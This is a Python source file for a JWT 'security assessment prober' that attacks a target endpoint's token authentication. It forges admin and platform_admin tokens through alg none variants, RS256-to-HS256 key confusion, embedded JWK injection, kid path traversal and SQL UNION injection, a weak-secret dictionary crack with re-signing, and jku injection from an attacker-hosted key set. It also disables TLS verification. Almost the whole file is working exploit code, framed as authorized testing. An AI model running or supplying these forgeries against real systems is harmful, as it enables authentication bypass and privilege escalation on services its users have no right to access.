#!/usr/bin/env python3
"""Standard JWT security assessment prober. Authorized testing only.
Validates JWT implementations against standard RFC specifications and known configuration flaws:
- alg: none (RFC 7519 unsigned tokens)
- RS256 -> HS256 Key/Algorithm Confusion
- Embedded JWK Header Injection (RFC 7515 / CVE-2018-0114)
- Key ID (KID) parameter manipulation (/dev/null, blank secret, SQL parameter injection)
- Weak HMAC secret dictionary auditing
- JKU (JWKS URI) header validation
- Prevents false positives by intercepting 301/302 redirects and establishing negative baselines
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import re
import ssl
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

try:
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.primitives import serialization
    HAVE_CRYPTO = True
except ImportError:
    HAVE_CRYPTO = False

try:
    import jwt
    from jwt.algorithms import RSAAlgorithm
    HAVE_PYJWT = True
except ImportError:
    HAVE_PYJWT = False


def b64url_encode(data: bytes) -> str:
    """Encode bytes to unpadded URL-safe Base64."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64url_decode(raw: str) -> bytes:
    """Decode unpadded URL-safe Base64 string to bytes."""
    pad = -len(raw) % 4
    return base64.urlsafe_b64decode(raw.encode("ascii") + b"=" * pad)


def parse_jwt(token: str) -> Tuple[Dict[str, Any], Dict[str, Any], str]:
    """Parse raw JWT into (header_dict, payload_dict, signature_str)."""
    parts = token.strip().split(".")
    if len(parts) < 2:
        raise ValueError("Invalid JWT format: expected at least header and payload segments")
    h = json.loads(b64url_decode(parts[0]))
    p = json.loads(b64url_decode(parts[1]))
    s = parts[2] if len(parts) > 2 else ""
    return h, p, s


class NoRedirect(urllib.request.HTTPRedirectHandler):
    """Intercept HTTP redirects to prevent false-positive acceptance on login pages."""
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def is_app_error(body: Any, status: int) -> bool:
    """Detect application-level error signals inside HTTP 200 bodies."""
    if status not in (200, 201, 204):
        return True
    if isinstance(body, dict):
        for err_key in ("error", "errors", "error_code", "err", "message"):
            if err_key in body:
                val = str(body[err_key]).lower()
                if any(sig in val for sig in (
                    "unauthorized", "forbidden", "invalid", "expired", "denied",
                    "signature", "malformed", "failed", "jwt", "auth", "token"
                )):
                    return True
        if "status" in body and body["status"] in (401, 403, "error", "unauthorized", "fail"):
            return True
    elif isinstance(body, str):
        low = body.lower()
        if any(sig in low for sig in (
            "unauthorized", "access denied", "jwt malformed", "invalid signature",
            "jwt expired", "token expired", "signature verification failed"
        )):
            return True
    return False


def send_token(
    url: str,
    token: Optional[str] = None,
    method: str = "GET",
    body: Optional[str | bytes] = None,
    headers: Optional[Dict[str, str]] = None,
    cookie: Optional[str] = None,
    timeout: float = 4.0,
) -> Dict[str, Any]:
    """Send HTTP request with optional Bearer JWT, intercepting redirects."""
    req_headers = {
        "User-Agent": "verumx8-jwt-probe",
        "Accept": "application/json, text/plain, */*",
    }
    if headers:
        req_headers.update(headers)
    if cookie:
        req_headers["Cookie"] = cookie
    if token is not None:
        req_headers["Authorization"] = f"Bearer {token}"

    data_bytes: Optional[bytes] = None
    if body is not None:
        if isinstance(body, str):
            data_bytes = body.encode("utf-8")
        else:
            data_bytes = body
        if "Content-Type" not in req_headers:
            if data_bytes.strip().startswith((b"{", b"[")):
                req_headers["Content-Type"] = "application/json"
            else:
                req_headers["Content-Type"] = "application/x-www-form-urlencoded"

    ctx = ssl._create_unverified_context()
    _scripts = Path(__file__).resolve().parent
    if str(_scripts) not in sys.path:
        sys.path.insert(0, str(_scripts))
    import http_choke  # noqa: WPS433

    opener = http_choke.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=ctx), url=url)
    req = urllib.request.Request(url, data=data_bytes, headers=req_headers, method=method.upper())

    try:
        with opener.open(req, timeout=timeout) as resp:
            raw_body = resp.read().decode("utf-8", errors="replace")
            try:
                parsed = json.loads(raw_body)
            except Exception:
                parsed = raw_body
            app_err = is_app_error(parsed, resp.status)
            body_hash = hashlib.sha256(raw_body.encode("utf-8")).hexdigest()
            return {
                "status": resp.status,
                "body": parsed,
                "raw_body": raw_body,
                "body_hash": body_hash,
                "headers": dict(resp.headers),
                "is_redirect": False,
                "location": None,
                "accepted": (resp.status in (200, 201, 204)) and not app_err,
                "app_error": app_err,
            }
    except urllib.error.HTTPError as e:
        raw_body = e.read().decode("utf-8", errors="replace") if e.fp else ""
        try:
            parsed = json.loads(raw_body)
        except Exception:
            parsed = raw_body
        is_redirect = e.code in (301, 302, 303, 307, 308)
        location = e.headers.get("Location") if e.headers else None
        body_hash = hashlib.sha256(raw_body.encode("utf-8")).hexdigest()
        return {
            "status": e.code,
            "body": parsed,
            "raw_body": raw_body,
            "body_hash": body_hash,
            "headers": dict(e.headers) if e.headers else {},
            "is_redirect": is_redirect,
            "location": location,
            "accepted": False,
            "app_error": True,
        }
    except Exception as exc:
        return {
            "status": 0,
            "error": str(exc),
            "body": None,
            "raw_body": "",
            "body_hash": "",
            "headers": {},
            "is_redirect": False,
            "location": None,
            "accepted": False,
            "app_error": True,
        }


def check_negative_baselines(
    url: str,
    method: str = "GET",
    body: Optional[str | bytes] = None,
    headers: Optional[Dict[str, str]] = None,
    cookie: Optional[str] = None,
    timeout: float = 4.0,
) -> Tuple[Dict[str, Any], Dict[str, Any]]:
    """Establish baseline responses for unauthenticated and garbage-token controls."""
    unauth = send_token(url, token=None, method=method, body=body, headers=headers, cookie=cookie, timeout=timeout)
    garbage_token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJnb29kZmFpdGhfcHJvYmUifQ.invalid_sig_check_12345"
    garbage = send_token(url, token=garbage_token, method=method, body=body, headers=headers, cookie=cookie, timeout=timeout)
    return unauth, garbage


def create_token_hmac(header: Dict[str, Any], payload: Dict[str, Any], secret_bytes: bytes, hash_alg=hashlib.sha256) -> str:
    """Create signed HMAC JWT."""
    h_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{h_b64}.{p_b64}".encode("ascii")
    sig = hmac.new(secret_bytes, signing_input, hash_alg).digest()
    return f"{h_b64}.{p_b64}.{b64url_encode(sig)}"


def probe_key_confusion(
    url: str,
    payload: Dict[str, Any],
    public_key_raw: str | bytes,
    method: str = "GET",
    body: Optional[str | bytes] = None,
    headers: Optional[Dict[str, str]] = None,
    cookie: Optional[str] = None,
    timeout: float = 4.0,
) -> List[Dict[str, Any]]:
    """Test RS256 -> HS256/384/512 Key Confusion using public key variations."""
    findings = []
    pem_str = public_key_raw.decode("utf-8", errors="replace") if isinstance(public_key_raw, bytes) else public_key_raw

    # Prepare key byte variants
    candidates: Dict[str, bytes] = {}
    candidates["pem_exact"] = pem_str.encode("utf-8")
    candidates["pem_stripped"] = pem_str.strip().encode("utf-8")
    body_only = "".join(l for l in pem_str.splitlines() if not l.startswith("-----")).strip()
    if body_only:
        candidates["pem_body_only"] = body_only.encode("utf-8")
        try:
            candidates["der_bytes"] = base64.b64decode(body_only)
        except Exception:
            pass

    for variant_name, key_bytes in candidates.items():
        for alg, hash_fn in [("HS256", hashlib.sha256), ("HS384", hashlib.sha384), ("HS512", hashlib.sha512)]:
            h = {"typ": "JWT", "alg": alg}
            t = create_token_hmac(h, payload, key_bytes, hash_fn)
            res = send_token(url, token=t, method=method, body=body, headers=headers, cookie=cookie, timeout=timeout)
            if res.get("accepted"):
                findings.append({
                    "test": "jwt_key_confusion",
                    "alg": alg,
                    "key_variant": variant_name,
                    "vulnerable": True,
                    "status": res["status"],
                    "body": res["body"],
                    "token": t,
                })
                return findings
    return findings


def probe_embedded_jwk(
    url: str,
    payload: Dict[str, Any],
    method: str = "GET",
    body: Optional[str | bytes] = None,
    headers: Optional[Dict[str, str]] = None,
    cookie: Optional[str] = None,
    timeout: float = 4.0,
) -> Optional[Dict[str, Any]]:
    """Test Embedded JWK Header Injection (RFC 7515 / CVE-2018-0114)."""
    if not (HAVE_CRYPTO and HAVE_PYJWT):
        return None

    try:
        private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        public_key = private_key.public_key()
        jwk_dict = json.loads(RSAAlgorithm.to_jwk(public_key))
        jwk_dict["kid"] = "vx8-embedded-key"
        jwk_dict["use"] = "sig"

        header = {
            "typ": "JWT",
            "alg": "RS256",
            "jwk": jwk_dict,
            "kid": "vx8-embedded-key",
        }
        token = jwt.encode(payload, private_key, algorithm="RS256", headers=header)
        res = send_token(url, token=token, method=method, body=body, headers=headers, cookie=cookie, timeout=timeout)
        if res.get("accepted"):
            return {
                "test": "jwt_embedded_jwk_injection",
                "vulnerable": True,
                "status": res["status"],
                "body": res["body"],
                "token": token,
            }
    except Exception:
        pass
    return None


def probe_kid_manipulation(
    url: str,
    payload: Dict[str, Any],
    method: str = "GET",
    body: Optional[str | bytes] = None,
    headers: Optional[Dict[str, str]] = None,
    cookie: Optional[str] = None,
    timeout: float = 4.0,
) -> List[Dict[str, Any]]:
    """Test Key ID (KID) manipulation: /dev/null, blank keys, and parameter injection."""
    findings = []
    kid_cases = [
        ("jwt_kid_dev_null", "/dev/null", b""),
        ("jwt_kid_dev_null_traversal", "../../../../../../../../dev/null", b""),
        ("jwt_kid_blank", "", b""),
        ("jwt_kid_sqli_union", "key1' UNION SELECT 'vx8secret'--", b"vx8secret"),
        ("jwt_kid_sqli_union_sqlite", "key1' UNION SELECT 'vx8secret'-- -", b"vx8secret"),
    ]

    for test_name, kid_val, secret_bytes in kid_cases:
        h = {"typ": "JWT", "alg": "HS256", "kid": kid_val}
        t = create_token_hmac(h, payload, secret_bytes)
        res = send_token(url, token=t, method=method, body=body, headers=headers, cookie=cookie, timeout=timeout)
        if res.get("accepted"):
            findings.append({
                "test": test_name,
                "kid": kid_val,
                "vulnerable": True,
                "status": res["status"],
                "body": res["body"],
                "token": t,
            })
            break
    return findings


def probe_weak_secrets(
    sample_token: str,
    url: str,
    payload: Dict[str, Any],
    custom_wordlist: Optional[List[str]] = None,
    method: str = "GET",
    body: Optional[str | bytes] = None,
    headers: Optional[Dict[str, str]] = None,
    cookie: Optional[str] = None,
    timeout: float = 4.0,
) -> Optional[Dict[str, Any]]:
    """Audit HMAC token against common weak secrets and forge elevated token if cracked."""
    try:
        parts = sample_token.strip().split(".")
        if len(parts) != 3:
            return None
        h = json.loads(b64url_decode(parts[0]))
        alg = h.get("alg", "")
        if not alg.startswith("HS"):
            return None

        hash_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
        hash_fn = hash_map.get(alg, hashlib.sha256)

        signing_input = f"{parts[0]}.{parts[1]}".encode("ascii")
        actual_sig = b64url_decode(parts[2])

        secrets = [
            "secret", "jwt", "admin", "password", "123456", "12345678",
            "root", "test", "key", "token", "default", "master",
            "development", "production", "guest", "changeme", "qwerty",
            "supersecret", "app_secret", "secret123", "secretkey",
        ]
        if custom_wordlist:
            secrets = custom_wordlist + secrets

        # Add domain heuristics
        domain = urllib.parse.urlparse(url).hostname or ""
        if domain:
            base_name = domain.split(".")[0]
            secrets.extend([domain, base_name, f"{base_name}secret", f"{base_name}jwt"])

        cracked_secret: Optional[str] = None
        for cand in secrets:
            sig = hmac.new(cand.encode("utf-8"), signing_input, hash_fn).digest()
            if hmac.compare_digest(sig, actual_sig):
                cracked_secret = cand
                break

        if cracked_secret is not None:
            # Forge elevated token
            forged_header = dict(h)
            forged_token = create_token_hmac(forged_header, payload, cracked_secret.encode("utf-8"), hash_fn)
            res = send_token(url, token=forged_token, method=method, body=body, headers=headers, cookie=cookie, timeout=timeout)
            return {
                "test": "jwt_weak_hmac_secret_cracked",
                "cracked_secret": cracked_secret,
                "vulnerable": True,
                "verified_acceptance": res.get("accepted", False),
                "status": res["status"],
                "body": res["body"],
                "token": forged_token,
            }
    except Exception:
        pass
    return None


def fetch_jwks(jwks_url: str, timeout: float = 4.0) -> Optional[str]:
    """Retrieve JWKS JSON string from remote URL."""
    try:
        ctx = ssl._create_unverified_context()
        _scripts = Path(__file__).resolve().parent
        if str(_scripts) not in sys.path:
            sys.path.insert(0, str(_scripts))
        import http_choke  # noqa: WPS433

        req = urllib.request.Request(jwks_url, headers={"User-Agent": "verumx8-jwt-probe"})
        opener = http_choke.build_opener(urllib.request.HTTPSHandler(context=ctx), url=jwks_url)
        with opener.open(req, timeout=timeout) as resp:
            return resp.read().decode("utf-8", errors="replace")
    except Exception:
        return None


def main() -> int:
    parser = argparse.ArgumentParser(description="JWT vulnerability and security posture prober")
    parser.add_argument("--url", required=True, help="Target endpoint expecting JWT in Authorization header")
    parser.add_argument("--method", default="GET", help="HTTP Method (GET, POST, PUT, PATCH, DELETE)")
    parser.add_argument("--body", help="Request body string (JSON or form)")
    parser.add_argument("--header", action="append", help="Extra header in 'Key: Value' format (can specify multiple)")
    parser.add_argument("--cookie", help="Optional session cookie string")
    parser.add_argument("--sample-token", help="Sample valid candidate JWT to inspect/tamper")
    parser.add_argument("--subject", default="admin", help="Subject claim to inject")
    parser.add_argument("--role", default="platform_admin", help="Role claim to inject")
    parser.add_argument("--audience", help="Optional audience claim to inject")
    parser.add_argument("--claims", help="JSON dictionary of additional claims to inject into payload")
    parser.add_argument("--public-key", help="File path or raw PEM string of target RSA public key for confusion tests")
    parser.add_argument("--jwks-url", help="JWKS endpoint URL for public key discovery")
    parser.add_argument("--jku", help="Attacker JWKS URL for jku header injection")
    parser.add_argument("--jku-secret", default="attacker-controlled-lab-jwk", help="Secret matching attacker JWKS")
    parser.add_argument("--secret-list", help="Path to custom HMAC secret wordlist file")
    parser.add_argument("--skip-baseline", action="store_true", help="Skip unauthenticated baseline filtering")
    parser.add_argument("--timeout", type=float, default=4.0, help="HTTP request timeout in seconds")
    parser.add_argument("--engagement", default="", help="Write a tool observation of this call")
    args = parser.parse_args()

    # Parse headers
    extra_headers: Dict[str, str] = {}
    if args.header:
        for h_str in args.header:
            if ":" in h_str:
                k, v = h_str.split(":", 1)
                extra_headers[k.strip()] = v.strip()

    # Base payload construction
    payload: Dict[str, Any] = {}
    if args.sample_token:
        try:
            _, orig_p, _ = parse_jwt(args.sample_token)
            payload = dict(orig_p)
        except Exception:
            pass

    payload["sub"] = args.subject
    payload["role"] = args.role
    if args.audience:
        payload["aud"] = args.audience
    if args.claims:
        try:
            extra_claims = json.loads(args.claims)
            if isinstance(extra_claims, dict):
                payload.update(extra_claims)
        except Exception as e:
            sys.stderr.write(f"[!] Warning: Failed to parse --claims JSON: {e}\n")

    results: List[Dict[str, Any]] = []

    # 1. Negative Baselines (Unauthenticated & Garbage Control)
    if not args.skip_baseline:
        unauth_res, garbage_res = check_negative_baselines(
            args.url, method=args.method, body=args.body, headers=extra_headers, cookie=args.cookie, timeout=args.timeout
        )
        if unauth_res.get("accepted") and garbage_res.get("accepted"):
            # If both unauthenticated and invalid signature return 200 without error, route is public/unprotected
            results.append({
                "test": "baseline_check",
                "status": "REFUTED_PUBLIC_OR_UNPROTECTED",
                "vulnerable": False,
                "message": f"Endpoint returned HTTP {unauth_res['status']} without authentication and with garbage token. Route is public-by-design or unprotected.",
                "unauth_status": unauth_res["status"],
                "garbage_status": garbage_res["status"],
            })
            print(json.dumps(results, indent=2))
            if args.engagement:
                try:
                    import observe

                    rec = observe.record_cli(
                        args.engagement,
                        tool="jwt-probe",
                        url=args.url,
                        method=args.method,
                        status=unauth_res.get("status"),
                        body=json.dumps(results)[:500],
                    )
                    if rec:
                        results[-1]["observation_id"] = rec.get("id")
                        print(json.dumps({"observation_id": rec.get("id")}))
                except Exception:
                    pass
            return 0

    # 2. Test: alg: none (RFC 7519 unsigned token variants)
    for alg in ["none", "None", "NONE", "nOnE"]:
        for omit_dot in [False, True]:
            h = {"typ": "JWT", "alg": alg}
            head = b64url_encode(json.dumps(h, separators=(",", ":")).encode("utf-8"))
            body_part = b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
            none_token = f"{head}.{body_part}" if omit_dot else f"{head}.{body_part}."
            res = send_token(
                args.url, token=none_token, method=args.method, body=args.body,
                headers=extra_headers, cookie=args.cookie, timeout=args.timeout
            )
            if res.get("accepted"):
                results.append({
                    "test": "jwt_alg_none",
                    "alg": alg,
                    "omit_trailing_dot": omit_dot,
                    "vulnerable": True,
                    "status": res["status"],
                    "body": res["body"],
                    "token": none_token,
                })
                break
        if any(r.get("test") == "jwt_alg_none" for r in results):
            break

    # 3. Test: Key Confusion (RS256 -> HS256)
    pub_key_content: Optional[str] = None
    if args.public_key:
        if os.path.isfile(args.public_key):
            try:
                with open(args.public_key, "r", encoding="utf-8") as f:
                    pub_key_content = f.read()
            except Exception as e:
                sys.stderr.write(f"[!] Warning: Could not read public key file: {e}\n")
        else:
            pub_key_content = args.public_key
    elif args.jwks_url:
        jwks_str = fetch_jwks(args.jwks_url, args.timeout)
        if jwks_str and HAVE_PYJWT and HAVE_CRYPTO:
            try:
                jwks = json.loads(jwks_str)
                keys = jwks.get("keys", [])
                if keys:
                    pub_obj = RSAAlgorithm.from_jwk(json.dumps(keys[0]))
                    pub_key_content = pub_obj.public_bytes(
                        serialization.Encoding.PEM,
                        serialization.PublicFormat.SubjectPublicKeyInfo
                    ).decode("utf-8")
            except Exception:
                pass

    if pub_key_content:
        confusion_findings = probe_key_confusion(
            args.url, payload, pub_key_content,
            method=args.method, body=args.body, headers=extra_headers,
            cookie=args.cookie, timeout=args.timeout
        )
        results.extend(confusion_findings)

    # 4. Test: Embedded JWK Header Injection (CVE-2018-0114)
    embedded_jwk_res = probe_embedded_jwk(
        args.url, payload, method=args.method, body=args.body,
        headers=extra_headers, cookie=args.cookie, timeout=args.timeout
    )
    if embedded_jwk_res:
        results.append(embedded_jwk_res)

    # 5. Test: Key ID (KID) Manipulation
    kid_findings = probe_kid_manipulation(
        args.url, payload, method=args.method, body=args.body,
        headers=extra_headers, cookie=args.cookie, timeout=args.timeout
    )
    results.extend(kid_findings)

    # 6. Test: Weak HMAC Secret Auditing
    custom_secrets = None
    if args.secret_list and os.path.isfile(args.secret_list):
        try:
            with open(args.secret_list, "r", encoding="utf-8", errors="replace") as sf:
                custom_secrets = [line.strip() for line in sf if line.strip() and not line.startswith("#")]
        except Exception:
            pass

    if args.sample_token:
        weak_res = probe_weak_secrets(
            args.sample_token, args.url, payload, custom_wordlist=custom_secrets,
            method=args.method, body=args.body, headers=extra_headers,
            cookie=args.cookie, timeout=args.timeout
        )
        if weak_res:
            results.append(weak_res)

    # 7. Test: JKU Header Injection
    if args.jku:
        h = {"typ": "JWT", "alg": "HS256", "jku": args.jku, "kid": "attacker-lab-key"}
        head = b64url_encode(json.dumps(h, separators=(",", ":")).encode("utf-8"))
        body_part = b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
        signing_input = f"{head}.{body_part}".encode("ascii")
        sig = hmac.new(args.jku_secret.encode("utf-8"), signing_input, hashlib.sha256).digest()
        jku_token = f"{head}.{body_part}.{b64url_encode(sig)}"
        res = send_token(
            args.url, token=jku_token, method=args.method, body=args.body,
            headers=extra_headers, cookie=args.cookie, timeout=args.timeout
        )
        results.append({
            "test": "jwt_jku_injection",
            "vulnerable": res.get("accepted", False),
            "status": res["status"],
            "body": res["body"],
            "token": jku_token,
        })

    if args.engagement:
        try:
            import observe

            rec = observe.record_cli(
                args.engagement,
                tool="jwt-probe",
                url=args.url,
                method=args.method,
                status=(results[-1].get("status") if results else None),
                body=json.dumps(results)[:500],
            )
            if rec:
                results.append({"observation_id": rec.get("id"), "tool": "jwt-probe"})
        except Exception:
            pass
    print(json.dumps(results, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())

